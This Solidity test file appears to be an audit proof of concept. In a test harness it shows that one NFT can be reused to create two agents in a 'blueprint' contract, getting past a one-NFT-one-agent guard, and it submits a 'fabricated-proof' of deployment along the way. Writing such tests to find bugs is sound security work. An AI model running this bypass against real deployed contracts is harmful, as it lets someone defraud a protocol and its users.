// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_306_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        address attacker = address(0xA11CE);
        uint256 tokenId = 1;

        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, tokenId);

        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 p1 = bytes32(uint256(0x1111));
        bytes32 p2 = bytes32(uint256(0x2222));

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(p1, "proposal1", attacker, "url1", tokenId);
        blueprint.submitProofOfDeployment(p1, req1, "fabricated-proof");

        // Attempt to reuse the same NFT for a second agent on a fresh project.
        // If the 1-NFT-1-Agent guard holds, this reverts and the test fails.
        bytes32 req2 = blueprint.createAgentWithNFT(p2, "proposal2", attacker, "url2", tokenId);
        vm.stopPrank();

        assertTrue(req2 != bytes32(0), "second agent creation with same NFT should have succeeded");
    }
}
